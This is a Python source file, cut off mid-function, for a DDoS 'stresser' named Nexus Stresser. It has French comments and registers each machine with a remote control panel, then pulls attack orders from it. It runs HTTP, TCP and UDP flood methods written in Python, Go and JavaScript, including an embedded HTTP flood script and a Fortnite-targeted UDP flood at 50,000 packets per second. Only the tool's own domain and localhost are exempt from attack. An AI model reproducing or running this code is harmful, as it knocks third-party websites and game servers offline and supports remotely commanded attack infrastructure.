#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NEXUS STRESSER - CONTROLEUR PRINCIPAL MULTI-LANGAGE
Supporte Python, Go et JavaScript pour les attaques HTTP/TCP/UDP

Fonctionnalités:
- Exécution de méthodes Python (.py)
- Exécution de méthodes Go (.go)
- Exécution de méthodes JavaScript (.js)
- Gestion des proxies
- Contrôle de la fréquence des requêtes
- Support multi-machines
"""

import os
import sys
import json
import time
import threading
import subprocess
import requests
import socket
import signal
import atexit
import platform
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Dict, List, Optional, Union
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Variable globale pour le contrôleur principal
_controller_instance = None

def signal_handler(signum, frame):
    """Gestionnaire de signal pour arrêter proprement le programme"""
    print(f"\n🛑 Signal reçu ({signum}) - Arrêt en cours...")
    if _controller_instance:
        _controller_instance.force_stop_all_attacks()
        _controller_instance.shutdown()
    sys.exit(0)

def cleanup_on_exit():
    """Fonction de nettoyage appelée à la sortie du programme"""
    print("\n🧹 Nettoyage de sortie en cours...")
    if _controller_instance:
        _controller_instance.force_stop_all_attacks()
        _controller_instance.shutdown()
    print("✅ Nettoyage terminé")

# Enregistrer les gestionnaires de signal et de sortie
signal.signal(signal.SIGINT, signal_handler)   # Ctrl+C
signal.signal(signal.SIGTERM, signal_handler)  # Signal de terminaison
atexit.register(cleanup_on_exit)               # Nettoyage automatique

class MethodExecutor:
    """Exécute des méthodes d'attaque dans différents langages"""
    
    def __init__(self, methods_dir: str = "methods"):
        self.methods_dir = Path(methods_dir)
        self.supported_languages = {
            '.py': 'python',
            '.go': 'go',
            '.js': 'node'
        }
        self.active_methods = {}
        self.stop_events = {}
        
    def list_available_methods(self) -> Dict[str, List[str]]:
        """Liste toutes les méthodes disponibles par langage"""
        methods = {}
        
        if not self.methods_dir.exists():
            print(f"❌ Dossier methods non trouvé: {self.methods_dir}")
            return methods
            
        for file_path in self.methods_dir.rglob("*"):
            if file_path.is_file():
                ext = file_path.suffix.lower()
                if ext in self.supported_languages:
                    lang = self.supported_languages[ext]
                    if lang not in methods:
                        methods[lang] = []
                    methods[lang].append(str(file_path))
        
        return methods
    
    def execute_python_method(self, method_path: str, target: str, port: int, duration: int, 
                            requests_per_second: int = 10000, proxies: List[str] = None) -> bool:
        """Exécute une méthode Python"""
        try:
            # Créer un script temporaire avec les paramètres
            script_content = f'''
import sys
import time
import threading
import socket
import random
import requests
from concurrent.futures import ThreadPoolExecutor

# Configuration
TARGET = "{target}"
PORT = {port}
DURATION = {duration}
REQUESTS_PER_SECOND = {requests_per_second}
PROXIES = {proxies or []}

# Importer la méthode
sys.path.append("{os.path.dirname(method_path)}")
method_name = "{os.path.basename(method_path).replace('.py', '')}"

try:
    # Exécuter la méthode
    exec(open("{method_path}").read())
    print(f"✅ Méthode Python {{method_name}} exécutée avec succès")
except Exception as e:
    print(f"❌ Erreur méthode Python {{method_name}}: {{e}}")
'''
            
            # Exécuter le script
            result = subprocess.run([sys.executable, '-c', script_content], 
                                  capture_output=True, text=True, timeout=duration + 10)
            
            if result.returncode == 0:
                print(f"✅ Méthode Python exécutée: {method_path}")
                return True
            else:
                print(f"❌ Erreur méthode Python: {result.stderr}")
                return False
                
        except Exception as e:
            print(f"❌ Erreur exécution Python: {e}")
            return False
    
    def execute_python_method_with_process(self, method_path: str, target: str, port: int, duration: int,
                                         requests_per_second: int = 10000, proxies: List[str] = None):
        """Exécute une méthode Python et retourne le processus pour pouvoir l'arrêter"""
        try:
            # Créer un script temporaire avec les paramètres
            script_content = f'''
import sys
import time
import threading
import socket
import random
import requests
from concurrent.futures import ThreadPoolExecutor

# Configuration
TARGET = "{target}"
PORT = {port}
DURATION = {duration}
REQUESTS_PER_SECOND = {requests_per_second}
PROXIES = {proxies or []}

# Importer la méthode
sys.path.append("{os.path.dirname(method_path)}")
method_name = "{os.path.basename(method_path).replace('.py', '')}"

try:
    # Exécuter la méthode
    exec(open("{method_path}").read())
    print(f"✅ Méthode Python {{method_name}} exécutée avec succès")
except Exception as e:
    print(f"❌ Erreur méthode Python {{method_name}}: {{e}}")
'''
            
            # Créer un fichier temporaire
            temp_script = f"temp_script_{int(time.time())}.py"
            with open(temp_script, 'w') as f:
                f.write(script_content)
            
            # Lancer le processus Python en arrière-plan
            process = subprocess.Popen([sys.executable, temp_script], 
                                    stdout=subprocess.PIPE, 
                                    stderr=subprocess.PIPE,
                                    text=True)
            
            # Stocker le nom du fichier temporaire pour le nettoyer plus tard
            process.temp_files = [temp_script]
            
            print(f"✅ Processus Python lancé: PID {process.pid}")
            return process
            
        except Exception as e:
            print(f"❌ Erreur exécution Python avec processus: {e}")
            return None
    
    def execute_go_method(self, method_path: str, target: str, port: int, duration: int,
                         requests_per_second: int = 10000, proxies: List[str] = None) -> bool:
        """Exécute une méthode Go en utilisant le fichier existant"""
        try:
            # Nettoyer la target comme dans attack_executor.py
            clean_target = target
            if clean_target.startswith('http://'):
                clean_target = clean_target.replace('http://', '')
            elif clean_target.startswith('https://'):
                clean_target = clean_target.replace('https://', '')
            
            # RÉSOLUTION DNS: Récupérer l'IP du nom de domaine
            try:
                print(f"🔍 Résolution DNS pour: {clean_target}")
                target_ip = socket.gethostbyname(clean_target)
                print(f"✅ IP résolue: {clean_target} -> {target_ip}")
            except socket.gaierror as e:
                print(f"❌ Erreur résolution DNS pour {clean_target}: {e}")
                print(f"⚠️ Utilisation du nom de domaine original: {clean_target}")
                target_ip = clean_target
            
            print(f"🔧 Compilation du fichier Go {method_path} pour l'attaque...")
            print(f"🎯 Target: {target_ip} (résolue depuis {clean_target}), Port: {port}, Durée: {duration}")
            
            try:
                print("🔨 Compilation du fichier Go...")
                # Compiler le fichier Go original depuis le répertoire methods
                methods_dir = os.path.dirname(method_path)
                temp_go_file = f"temp_method_{int(time.time())}.go"
                print(f"📁 Compilation depuis le répertoire: {methods_dir}")
                compile_result = subprocess.run(['go', 'build', '-o', f"{temp_go_file}.exe", os.path.basename(method_path)], 
                                             capture_output=True, text=True, timeout=30, cwd=methods_dir)
                
                if compile_result.returncode == 0:
                    print(f"✅ Compilation Go réussie: {temp_go_file}.exe")
                    
                    # Exécuter le binaire compilé avec les paramètres en ligne de commande
                    print("🚀 Exécution du binaire Go avec paramètres...")
                    # Utiliser le chemin absolu complet de l'exécutable
                    exe_path = os.path.join(methods_dir, f"{temp_go_file}.exe")
                    print(f"📁 Chemin exécutable: {exe_path}")
                    cmd = [exe_path, "-target", target_ip, "-port", str(port), "-duration", str(duration)]
                    exec_result = subprocess.run(cmd, capture_output=True, text=True, timeout=duration + 10)
                    
                    if exec_result.returncode == 0:
                        print(f"✅ Méthode Go exécutée: {method_path}")
                        print(f"📤 Sortie Go: {exec_result.stdout}")
                        return True
                    else:
                        print(f"❌ Erreur exécution Go: {exec_result.stderr}")
                        print(f"📋 Sortie Go: {exec_result.stdout}")
                        return False
                else:
                    print(f"❌ Erreur compilation Go: {compile_result.stderr}")
                    print(f"📋 Sortie compilation: {compile_result.stdout}")
                    return False
                    
            finally:
                # Nettoyer les fichiers temporaires
                for temp_file in [temp_go_file, f"{temp_go_file}.exe"]:
                    if os.path.exists(temp_file):
                        os.remove(temp_file)
                        
        except Exception as e:
            print(f"❌ Erreur exécution Go: {e}")
            return False
    
    def execute_go_method_with_process(self, method_path: str, target: str, port: int, duration: int,
                                     requests_per_second: int = 10000, proxies: List[str] = None):
        """Exécute une méthode Go et retourne le processus pour pouvoir l'arrêter"""
        try:
            # Nettoyer la target comme dans attack_executor.py
            clean_target = target
            if clean_target.startswith('http://'):
                clean_target = clean_target.replace('http://', '')
            elif clean_target.startswith('https://'):
                clean_target = clean_target.replace('https://', '')
            
            # RÉSOLUTION DNS: Récupérer l'IP du nom de domaine
            try:
                print(f"🔍 Résolution DNS pour: {clean_target}")
                target_ip = socket.gethostbyname(clean_target)
                print(f"✅ IP résolue: {clean_target} -> {target_ip}")
            except socket.gaierror as e:
                print(f"❌ Erreur résolution DNS pour {clean_target}: {e}")
                print(f"⚠️ Utilisation du nom de domaine original: {clean_target}")
                target_ip = clean_target
            
            print(f"🔧 Compilation du fichier Go {method_path} pour l'attaque...")
            print(f"🎯 Target: {target_ip} (résolue depuis {clean_target}), Port: {port}, Durée: {duration}")
            
            # Créer un nom de fichier temporaire pour l'exécutable
            temp_go_file = f"temp_method_{int(time.time())}.go"
            print(f"🎯 Fichier Go configuré pour attaquer l'IP: {target_ip}:{port}")
            
            try:
                print("🔨 Compilation du fichier Go...")
                # Compiler le fichier Go original depuis le répertoire methods
                methods_dir = os.path.dirname(method_path)
                print(f"📁 Compilation depuis le répertoire: {methods_dir}")
                compile_result = subprocess.run(['go', 'build', '-o', f"{temp_go_file}.exe", os.path.basename(method_path)], 
                                             capture_output=True, text=True, timeout=30, cwd=methods_dir)
                
                if compile_result.returncode == 0:
                    print(f"✅ Compilation Go réussie: {temp_go_file}.exe")
                    
                    # Lancer le processus Go avec sortie en temps réel et paramètres
                    print("🚀 Lancement du processus Go avec logs en temps réel...")
                    # Utiliser le chemin absolu complet de l'exécutable
                    exe_path = os.path.join(methods_dir, f"{temp_go_file}.exe")
                    print(f"📁 Chemin exécutable: {exe_path}")
                    cmd = [exe_path, "-target", target_ip, "-port", str(port), "-duration", str(duration)]
                    process = subprocess.Popen(cmd, 
                                            stdout=subprocess.PIPE, 
                                            stderr=subprocess.PIPE,
                                            text=True,
                                            bufsize=1,
                                            universal_newlines=True)
                    
                    print(f"✅ Processus Go lancé: PID {process.pid}")
                    
                    # Démarrer un thread pour lire la sortie en temps réel
                    def read_output():
                        try:
                            while True:
                                output = process.stdout.readline()
                                if output:
                                    print(f"📤 GO [{process.pid}]: {output.strip()}")
                                else:
                                    break
                        except Exception as e:
                            print(f"⚠️ Erreur lecture sortie Go: {e}")
                    
                    # Démarrer un thread pour lire les erreurs en temps réel
                    def read_errors():
                        try:
                            while True:
                                error = process.stderr.readline()
                                if error:
                                    print(f"❌ GO [{process.pid}]: {error.strip()}")
                                else:
                                    break
                        except Exception as e:
                            print(f"⚠️ Erreur lecture erreurs Go: {e}")
                    
                    # Démarrer les threads de lecture
                    output_thread = threading.Thread(target=read_output, daemon=True)
                    error_thread = threading.Thread(target=read_errors, daemon=True)
                    output_thread.start()
                    error_thread.start()
                    
                    # Stocker le nom du fichier temporaire pour le nettoyer plus tard
                    process.temp_files = [temp_go_file, f"{temp_go_file}.exe"]
                    
                    return process
                else:
                    print(f"❌ Erreur compilation Go: {compile_result.stderr}")
                    print(f"📋 Sortie compilation: {compile_result.stdout}")
                    return None
                    
            except Exception as e:
                print(f"❌ Erreur lancement processus Go: {e}")
                return None
                
        except Exception as e:
            print(f"❌ Erreur exécution Go avec processus: {e}")
            return None
    
    def execute_fortnite_method_with_process(self, method_path: str, target: str, port: int, duration: int,
                                           requests_per_second: int = 10000, proxies: List[str] = None):
        """Exécute spécifiquement la méthode Fortnite UDP avec paramètres optimisés"""
        try:
            print(f"🎮 LANCEMENT MÉTHODE FORTNITE UDP SPÉCIALISÉE")
            print(f"🎯 Target: {target}:{port}")
            print(f"⏱️  Durée: {duration} secondes")
            print(f"📦 PPS: {requests_per_second}")
            
            # Nettoyer la target
            clean_target = target
            if clean_target.startswith('http://'):
                clean_target = clean_target.replace('http://', '')
            elif clean_target.startswith('https://'):
                clean_target = clean_target.replace('https://', '')
            
            # RÉSOLUTION DNS: Récupérer l'IP du nom de domaine
            try:
                print(f"🔍 Résolution DNS pour: {clean_target}")
                target_ip = socket.gethostbyname(clean_target)
                print(f"✅ IP résolue: {clean_target} -> {target_ip}")
            except socket.gaierror as e:
                print(f"❌ Erreur résolution DNS pour {clean_target}: {e}")
                print(f"⚠️ Utilisation du nom de domaine original: {clean_target}")
                target_ip = clean_target
            
            print(f"🔧 Compilation du fichier Fortnite Go {method_path}...")
            print(f"🎮 Méthode Fortnite UDP spécialisée pour {target_ip}:{port}")
            
            # Créer un nom de fichier temporaire pour l'exécutable
            temp_go_file = f"fortnite_method_{int(time.time())}.go"
            print(f"🎮 Fichier Fortnite Go configuré pour attaquer l'IP: {target_ip}:{port}")
            
            try:
                print("🔨 Compilation du fichier Fortnite Go...")
                # Compiler le fichier Go original depuis le répertoire methods
                methods_dir = os.path.dirname(method_path)
                print(f"📁 Compilation depuis le répertoire: {methods_dir}")
                compile_result = subprocess.run(['go', 'build', '-o', f"{temp_go_file}.exe", os.path.basename(method_path)], 
                                             capture_output=True, text=True, timeout=30, cwd=methods_dir)
                
                if compile_result.returncode == 0:
                    print(f"✅ Compilation Fortnite Go réussie: {temp_go_file}.exe")
                    
                    # Lancer le processus Fortnite avec paramètres optimisés
                    print("🚀 Lancement du processus Fortnite UDP avec logs en temps réel...")
                    # Utiliser le chemin absolu complet de l'exécutable
                    exe_path = os.path.join(methods_dir, f"{temp_go_file}.exe")
                    print(f"📁 Chemin exécutable Fortnite: {exe_path}")
                    
                    # Paramètres optimisés pour Fortnite: threads=20, pps=50000
                    cmd = [exe_path, target_ip, str(port), str(duration), "20", "50000"]
                    print(f"🎮 Commande Fortnite: {' '.join(cmd)}")
                    
                    process = subprocess.Popen(cmd, 
                                            stdout=subprocess.PIPE, 
                                            stderr=subprocess.PIPE,
                                            text=True,
                                            bufsize=1,
                                            universal_newlines=True)
                    
                    print(f"✅ Processus Fortnite lancé: PID {process.pid}")
                    
                    # Démarrer un thread pour lire la sortie en temps réel
                    def read_output():
                        try:
                            while True:
                                output = process.stdout.readline()
                                if output:
                                    print(f"🎮 FORTNITE [{process.pid}]: {output.strip()}")
                                else:
                                    break
                        except Exception as e:
                            print(f"⚠️ Erreur lecture sortie Fortnite: {e}")
                    
                    # Démarrer un thread pour lire les erreurs en temps réel
                    def read_errors():
                        try:
                            while True:
                                error = process.stderr.readline()
                                if error:
                                    print(f"❌ FORTNITE [{process.pid}]: {error.strip()}")
                                else:
                                    break
                        except Exception as e:
                            print(f"⚠️ Erreur lecture erreurs Fortnite: {e}")
                    
                    # Démarrer les threads de lecture
                    output_thread = threading.Thread(target=read_output, daemon=True)
                    error_thread = threading.Thread(target=read_errors, daemon=True)
                    output_thread.start()
                    error_thread.start()
                    
                    # Stocker le nom du fichier temporaire pour le nettoyer plus tard
                    process.temp_files = [temp_go_file, f"{temp_go_file}.exe"]
                    
                    return process
                else:
                    print(f"❌ Erreur compilation Fortnite Go: {compile_result.stderr}")
                    print(f"📋 Sortie compilation: {compile_result.stdout}")
                    return None
                    
            except Exception as e:
                print(f"❌ Erreur lancement processus Fortnite Go: {e}")
                return None
                
        except Exception as e:
            print(f"❌ Erreur exécution Fortnite avec processus: {e}")
            return None
    
    def execute_javascript_method(self, method_path: str, target: str, port: int, duration: int,
                                requests_per_second: int = 10000, proxies: List[str] = None) -> bool:
        """Exécute une méthode JavaScript"""
        try:
            # Créer un script JavaScript temporaire
            js_code = f'''
const http = require('http');
const https = require('https');

// Configuration
const TARGET = "{target}";
const PORT = {port};
const DURATION = {duration};
const REQUESTS_PER_SECOND = {requests_per_second};
const PROXIES = {json.dumps(proxies or [])};

console.log(`JavaScript Method: Attaque sur ${{TARGET}}:${{PORT}} pendant ${{DURATION}}s`);
console.log(`Frequence: ${{REQUESTS_PER_SECOND}} req/s`);

// Fonction d'attaque HTTP
function sendHttpRequest() {{
    return new Promise((resolve) => {{
        const options = {{
            hostname: TARGET,
            port: PORT,
            path: '/',
            method: 'GET',
            headers: {{
                'User-Agent': 'NexusStresser/1.0',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Cache-Control': 'no-cache'
            }}
        }};
        
        const req = http.request(options, (res) => {{
            res.on('data', () => {{}});
            res.on('error', () => resolve());
            res.on('end', () => resolve());
        }});
        
        req.on('error', () => resolve());
        req.setTimeout(1000, () => {{
            req.destroy();
            resolve();
        }});
        
        req.end();
    }});
}}

// Boucle principale
const startTime = Date.now();
const interval = 1000 / REQUESTS_PER_SECOND;
let requestCount = 0;

function attack() {{
    if (Date.now() - startTime >= DURATION * 1000) {{
        console.log(`JavaScript Method terminee - ${{requestCount}} requetes envoyees`);
        return;
    }}
    
    sendHttpRequest().then(() => {{
        requestCount++;
        if (requestCount % 1000 === 0) {{
            console.log(`Requetes envoyees: ${{requestCount}}`);
        }}
    }});
    
    setTimeout(attack, interval);
}}

attack();
'''
            
            # Créer un fichier JS temporaire
            temp_js_file = f"temp_method_{int(time.time())}.js"
            with open(temp_js_file, 'w') as f:
                f.write(js_code)
            
            try:
                # Exécuter avec Node.js
                result = subprocess.run(['node', temp_js_file], 
                                      capture_output=True, text=True, timeout=duration + 10)
                
                if result.returncode == 0:
                    print(f"✅ Méthode JavaScript exécutée: {method_path}")
                    return True
                else:
                    print(f"❌ Erreur méthode JavaScript: {result.stderr}")
                    return False
                    
            finally:
                # Nettoyer le fichier temporaire
                if os.path.exists(temp_js_file):
                    os.remove(temp_js_file)
                    
        except Exception as e:
            print(f"❌ Erreur exécution JavaScript: {e}")
            return False
    
    def execute_javascript_method_with_process(self, method_path: str, target: str, port: int, duration: int,
                                             requests_per_second: int = 10000, proxies: List[str] = None):
        """Exécute une méthode JavaScript et retourne le processus pour pouvoir l'arrêter"""
        try:
            # Créer un script JavaScript temporaire
            js_code = f'''
const http = require('http');
const https = require('https');

// Configuration
const TARGET = "{target}";
const PORT = {port};
const DURATION = {duration};
const REQUESTS_PER_SECOND = {requests_per_second};
const PROXIES = {json.dumps(proxies or [])};

console.log(`JavaScript Method: Attaque sur ${{TARGET}}:${{PORT}} pendant ${{DURATION}}s`);
console.log(`Frequence: ${{REQUESTS_PER_SECOND}} req/s`);

// Fonction d'attaque HTTP
function sendHttpRequest() {{
    return new Promise((resolve) => {{
        const options = {{
            hostname: TARGET,
            port: PORT,
            path: '/',
            method: 'GET',
            headers: {{
                'User-Agent': 'NexusStresser/1.0',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Cache-Control': 'no-cache'
            }}
        }};
        
        const req = http.request(options, (res) => {{
            res.on('data', () => {{}});
            res.on('error', () => resolve());
            res.on('end', () => resolve());
        }});
        
        req.on('error', () => resolve());
        req.setTimeout(1000, () => {{
            req.destroy();
            resolve();
        }});
        
        req.end();
    }});
}}

// Boucle principale
const startTime = Date.now();
const interval = 1000 / REQUESTS_PER_SECOND;
let requestCount = 0;

function attack() {{
    if (Date.now() - startTime >= DURATION * 1000) {{
        console.log(`JavaScript Method terminee - ${{requestCount}} requetes envoyees`);
        return;
    }}
    
    sendHttpRequest().then(() => {{
        requestCount++;
        if (requestCount % 1000 === 0) {{
            console.log(`Requetes envoyees: ${{requestCount}}`);
        }}
    }});
    
    setTimeout(attack, interval);
}}

attack();
'''
            
            # Créer un fichier JS temporaire
            temp_js_file = f"temp_method_{int(time.time())}.js"
            with open(temp_js_file, 'w') as f:
                f.write(js_code)
            
            # Lancer le processus Node.js en arrière-plan
            process = subprocess.Popen(['node', temp_js_file], 
                                    stdout=subprocess.PIPE, 
                                    stderr=subprocess.PIPE,
                                    text=True)
            
            # Stocker le nom du fichier temporaire pour le nettoyer plus tard
            process.temp_files = [temp_js_file]
            
            print(f"✅ Processus JavaScript lancé: PID {process.pid}")
            return process
            
        except Exception as e:
            print(f"❌ Erreur exécution JavaScript avec processus: {e}")
            return None
    
    def execute_method(self, method_path: str, target: str, port: int, duration: int,
                      requests_per_second: int = 10000, proxies: List[str] = None) -> bool:
        """Exécute une méthode selon son extension"""
        ext = Path(method_path).suffix.lower()
        
        if ext == '.py':
            return self.execute_python_method(method_path, target, port, duration, requests_per_second, proxies)
        elif ext == '.go':
            return self.execute_go_method(method_path, target, port, duration, requests_per_second, proxies)
        elif ext == '.js':
            return self.execute_javascript_method(method_path, target, port, duration, requests_per_second, proxies)
        else:
            print(f"❌ Langage non supporté: {ext}")
            return False
    
    def execute_method_with_process(self, method_path: str, target: str, port: int, duration: int,
                                  requests_per_second: int = 10000, proxies: List[str] = None):
        """Exécute une méthode et retourne le processus pour pouvoir l'arrêter"""
        ext = Path(method_path).suffix.lower()
        
        # PRIORITÉ: Vérifier si c'est la méthode Fortnite
        if 'udp_fortnite' in method_path.lower():
            print(f"🎮 DÉTECTION MÉTHODE FORTNITE - Utilisation de la méthode spécialisée")
            return self.execute_fortnite_method_with_process(method_path, target, port, duration, requests_per_second, proxies)
        elif ext == '.py':
            return self.execute_python_method_with_process(method_path, target, port, duration, requests_per_second, proxies)
        elif ext == '.go':
            return self.execute_go_method_with_process(method_path, target, port, duration, requests_per_second, proxies)
        elif ext == '.js':
            return self.execute_javascript_method_with_process(method_path, target, port, duration, requests_per_second, proxies)
        else:
            print(f"❌ Langage non supporté: {ext}")
            return None

class NexusController:
    """Contrôleur principal pour Nexus Stresser"""
    
    def __init__(self):
        self.executor = MethodExecutor()
        # API PHP - URL de l'API
        # Par défaut: https://nexus-stresser.fr
        # Vous pouvez aussi définir la variable d'environnement API_URL
        self.api_base_url = os.getenv("API_URL", "https://nexus-stresser.fr")
        # URLs directes vers les fichiers PHP (pas besoin de .htaccess)
        self.api_url = f"{self.api_base_url}/api/attacks.php"  # Pour récupérer les attaques
        self.ping_url = f"{self.api_base_url}/api/ping.php"  # Pour ping
        self.machine_ping_url = self.ping_url  # Alias pour compatibilité (ancien nom)
        self.blacklist_api_url = "https://nexus-stresser.fr/panel/api/check_blacklist.php"  # Garde l'ancienne pour blacklist
        self.active_attacks = {}
        self.stop_event = threading.Event()
        self.check_interval = 1  # Vérification toutes les 1 seconde comme attack_executor.py
        self.attack_processes = {}  # Stocke les processus d'attaque pour pouvoir les arrêter
        self.ping_interval = 5  # Ping toutes les 5 secondes pour rester actif
        self.server_id = None  # ID du serveur assigné par l'API
        
        # Liste des domaines/IPs BLOQUÉS (protection du serveur)
        self.blocked_domains = [
            'nexus-stresser.fr',
            'www.nexus-stresser.fr',
            'localhost',
            '127.0.0.1',
            '0.0.0.0',
            '::1'
        ]
        
        # Vérifier que Go est installé
        self.check_go_installation()
        
    def check_go_installation(self):
        """Vérifie que Go est installé et fonctionne"""
        try:
            print("🔍 Vérification de l'installation Go...")
            
            # Vérifier la version de Go
            go_version = subprocess.run(['go', 'version'], 
                                      capture_output=True, text=True, timeout=10)
            
            if go_version.returncode == 0:
                print(f"✅ Go installé: {go_version.stdout.strip()}")
                
                # Vérifier que go build fonctionne
                test_go = '''
package main
import "fmt"
func main() {
    fmt.Println("Test Go OK")
}
'''
                
                # Créer un fichier de test temporaire
                test_file = "test_go.go"
                with open(test_file, 'w') as f:
                    f.write(test_go)
                
                try:
                    # Tester la compilation
                    build_result = subprocess.run(['go', 'build', '-o', 'test_go.exe', test_file], 
                                               capture_output=True, text=True, timeout=30)
                    
                    if build_result.returncode == 0:
                        print("✅ Compilation Go testée avec succès")
                        
                        # Tester l'exécution
                        exec_result = subprocess.run(['./test_go.exe'], 
                                                  capture_output=True, text=True, timeout=10)
                        
                        if exec_result.returncode == 0:
                            print(f"✅ Exécution Go testée avec succès: {exec_result.stdout.strip()}")
                        else:
                            print(f"⚠️ Exécution Go échouée: {exec_result.stderr}")
                    else:
                        print(f"⚠️ Compilation Go test échouée: {build_result.stderr}")
                        
                finally:
                    # Nettoyer les fichiers de test
                    for test_file_cleanup in [test_file, 'test_go.exe']:
                        if os.path.exists(test_file_cleanup):
                            os.remove(test_file_cleanup)
                            
            else:
                print(f"❌ Go non installé ou non accessible: {go_version.stderr}")
                print("💡 Installez Go depuis: https://golang.org/dl/")
                
        except Exception as e:
            print(f"⚠️ Erreur lors de la vérification Go: {e}")
            print("💡 Vérifiez que Go est dans votre PATH")
        
    def get_machine_info(self) -> Dict[str, str]:
        """Récupère les informations de la machine (nom et IP)"""
        try:
            # Obtenir le nom de la machine
            machine_name = platform.node() or socket.gethostname() or "Unknown_Machine"
            
            # Obtenir l'IP locale
            try:
                # Se connecter à un serveur externe pour obtenir l'IP publique
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.connect(("8.8.8.8", 80))
                local_ip = s.getsockname()[0]
                s.close()
            except:
                local_ip = "127.0.0.1"
            
            # Essayer d'obtenir l'IP publique via une API externe
            public_ip = local_ip
            try:
                response = requests.get("https://api.ipify.org", timeout=3, verify=False)
                if response.status_code == 200:
                    public_ip = response.text.strip()
            except:
                pass  # Utiliser l'IP locale si l'API échoue
            
            return {
                'machine_name': machine_name,
                'ip_address': public_ip,
                'language': 'python'
            }
        except Exception as e:
            print(f"⚠️ Erreur récupération infos machine: {e}")
            return {
                'machine_name': 'Unknown_Machine',
                'ip_address': '0.0.0.0',
                'language': 'python'
            }
    
    def ping_server(self):
        """Envoie un ping au serveur pour s'enregistrer comme machine active"""
        try:
            machine_info = self.get_machine_info()
            
            # API PHP - format simplifié
            payload = {
                'server_id': self.server_id,  # None la première fois, puis l'ID assigné
                'ip': machine_info['ip_address']
            }
            
            response = requests.post(
                self.ping_url,
                json=payload,
                timeout=5,
                verify=False
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get('success'):
                    # Sauvegarder l'ID du serveur pour les prochains pings
                    server_data = data.get('data', {})
                    if 'server_id' in server_data:
                        if self.server_id != server_data['server_id']:
                            self.server_id = server_data['server_id']
                            print(f"✅ Serveur enregistré: {self.server_id} ({machine_info['ip_address']})")
                    return True
            else:
                print(f"⚠️ Erreur ping serveur: HTTP {response.status_code}")
                return False
                
        except Exception as e:
            print(f"⚠️ Erreur ping serveur: {e}")
            return False
    
    def start_machine_ping_thread(self):
        """Démarre un thread qui ping le serveur périodiquement"""
        def ping_loop():
            # Ping immédiat au démarrage
            self.ping_server()
            
            # Puis ping périodiquement
            while not self.stop_event.is_set():
                try:
                    time.sleep(self.ping_interval)
                    if not self.stop_event.is_set():
                        self.ping_server()
                except Exception as e:
                    print(f"⚠️ Erreur dans la boucle de ping: {e}")
                    time.sleep(self.ping_interval)
        
        ping_thread = threading.Thread(target=ping_loop, daemon=True)
        ping_thread.start()
        print(f"📡 Thread de ping démarré (ping toutes les {self.ping_interval} secondes)")
    
    def extract_domain_from_target(self, target: str) -> str:
        """Extrait le domaine d'une cible (URL, IP, ou domaine)"""
        # Nettoyer la target
        clean_target = target.strip()
        
        # Retirer les protocoles http:// et https://
        if clean_target.startswith('http://'):
            clean_target = clean_target.replace('http://', '')
        elif clean_target.startswith('https://'):
            clean_target = clean_target.replace('https://', '')
        
        # Retirer le port si présent
        if ':' in clean_target:
            clean_target = clean_target.split(':')[0]
        
        # Retirer le chemin si présent
        if '/' in clean_target:
            clean_target = clean_target.split('/')[0]
        
        return clean_target.lower()
    
    def is_target_blocked(self, target: str):
        """
        Vérifie si une cible est bloquée (blacklistée ou dans la liste des domaines bloqués)
        Retourne (est_bloqué, raison)
        """
        # Extraire le domaine de la cible
        domain = self.extract_domain_from_target(target)
        
        # Vérifier dans la liste locale des domaines bloqués
        for blocked in self.blocked_domains:
            if blocked.lower() in domain or domain in blocked.lower():
                return True, f"❌ BLOQUÉ: La cible '{target}' contient le domaine bloqué '{blocked}' (protection serveur)"
        
        # Vérifier aussi la target originale
        target_lower = target.lower()
        for blocked in self.blocked_domains:
            if blocked.lower() in target_lower:
                return True, f"❌ BLOQUÉ: La cible '{target}' contient '{blocked}' (protection serveur)"
        
        # Vérifier via l'API blacklist (optionnel, mais peut ralentir)
        try:
            response = requests.post(
                self.blacklist_api_url,
                json={'target': target},
                timeout=3,
                verify=False
            )
            if response.status_code == 200:
                data = response.json()
                if data.get('success') and data.get('blacklisted'):
                    reason = data.get('reason', 'Blacklisté')
                    return True, f"❌ BLOQUÉ: La cible '{target}' est blacklistée - {reason}"
        except Exception as e:
            # Si l'API échoue, on continue quand même (pas bloquant)
            pass
        
        return False, ""
    
    def get_attack_list(self) -> List[Dict]:
        """Récupère la liste des attaques depuis l'API PHP"""
        try:
            # Récupérer les attaques pour ce serveur spécifique
            url = f"{self.api_url}?server_id={self.server_id}" if self.server_id else self.api_url
            response = requests.get(url, timeout=5, verify=False)
            
            if response.status_code == 200:
                data = response.json()
                if data.get('success'):
                    attacks = data.get('data', [])
                    # Convertir le format de l'API Go vers le format attendu
                    converted_attacks = []
                    for attack in attacks:
                        # Filtrer seulement les attaques "running"
                        if attack.get('status') == 'running':
                            converted_attacks.append({
                                'id': attack.get('id'),
                                'target': attack.get('target'),
                                'port': attack.get('port'),
                                'method': attack.get('method'),
                                'duration_secondes': attack.get('duration')
                            })
                    return converted_attacks
            return []
        except Exception as e:
            print(f"⚠️ Erreur API: {e}")
            return []
    
    def start_attack(self, attack_info: Dict) -> bool:
        """Démarre une attaque avec la méthode appropriée exactement comme attack_executor.py"""
        attack_id = attack_info['id']
        target = attack_info['target']
        port = attack_info['port']
        method = attack_info['method']
        duration = attack_info['duration_secondes']
        
        # 🛡️ PROTECTION: Vérifier si la cible est bloquée AVANT de lancer l'attaque
        is_blocked, reason = self.is_target_blocked(target)
        if is_blocked:
            print(f"🚫 ATTENTION: Attaque {attack_id} BLOQUÉE - {reason}")
            print(f"🛡️ PROTECTION SERVEUR: Les attaques sur nexus-stresser.fr sont interdites")
            return False
        
        # Nettoyer la target comme dans attack_executor.py
        clean_target = target
        if clean_target.startswith('http://'):
            clean_target = clean_target.replace('http://', '')
        elif clean_target.startswith('https://'):
            clean_target = clean_target.replace('https://', '')
        
        # Vérifier aussi après nettoyage (au cas où)
        is_blocked_clean, reason_clean = self.is_target_blocked(clean_target)
        if is_blocked_clean:
